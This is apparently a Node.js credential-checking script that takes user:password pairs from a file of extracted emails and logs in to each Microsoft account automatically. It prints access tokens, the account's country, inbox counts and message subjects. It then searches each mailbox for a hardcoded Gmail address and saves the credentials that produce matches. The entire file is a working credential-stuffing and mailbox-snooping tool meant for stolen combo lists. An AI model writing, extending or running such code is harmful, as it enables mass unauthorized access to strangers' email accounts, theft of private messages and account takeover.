import {
    getIdp,
    goAuth,
    login,
    getToken,
    getCountry,
    getStats,
    search
} from "./utils/helpers.js";

import axios from 'axios';
import { v4 as uuidv4 } from 'uuid';

import { wrapper } from 'axios-cookiejar-support';
import { CookieJar } from 'tough-cookie';

import fs from "fs";
import readline from "readline";

const filter = async (user, pass) => {

    const jar = new CookieJar();
    const client = wrapper(axios.create({ jar }));

    const coid = uuidv4();

    try {

        const idpResponse = await getIdp(client, user, coid);
        
        if (idpResponse.includes("MSAccount")) {

            const { url, ppft, ad } = await goAuth(client, user, coid);
        
            const { cookies, code } = await login(jar, client, user, pass, coid, url, ppft, ad);
        
            console.log(`Code : ${code}`);
        
            const { cid, atk } = await getToken(client, cookies, code);
        
            console.log(`ATK : ${atk}`);
        
            const country = await getCountry(client, atk, cid);
        
            console.log("Country : ", country);
        
            const { totalInbox, totalUnread, inboxSubject } = await getStats (client, user, coid, atk);
        
            console.log('Total Inbox Message:', totalInbox);
            console.log('Total Unread Message:', totalUnread);
            console.log('Inbox Subject:', inboxSubject);
        
            const k = "covowakafoj66@gmail.com";
        
            const searchResponse = await search(client, k, atk, cid);

            console.log(`Total keyword matches : ${searchResponse[0]?.Total}`);
            
            if(searchResponse[0]?.Total >= 1) {
                writeStream.write(`${user}:${pass} - ${country} - ${searchResponse[0].Total}\n`);
            }

        } else if (
            idpResponse.includes("Neither") ||
            idpResponse.includes("Both") ||
            idpResponse.includes("Placeholder") ||
            idpResponse.includes("OrgId")
        ) {
            // Unsupported or enterprise account path; considered a failure
            throw new Error("Unsupported account type");
        }

    } catch (error) {
        console.log(error);
        logsWriteStream.write(error.message);
    }
}

const inputFilePath = `./downloads/extracted_emails.txt`;
const outputFilePath = `./filtered_emails.txt`;
const logsFilePath = `./logs.txt`;

const readStream = fs.createReadStream(inputFilePath);

const writeStream = fs.createWriteStream(outputFilePath);

const logsWriteStream = fs.createWriteStream(logsFilePath);

const rl = readline.createInterface({
    input: readStream,
    crlfDelay: Infinity,
});

for await (const line of rl) {
    const [user, pass] = line.split(':');
    await filter(user, pass);
}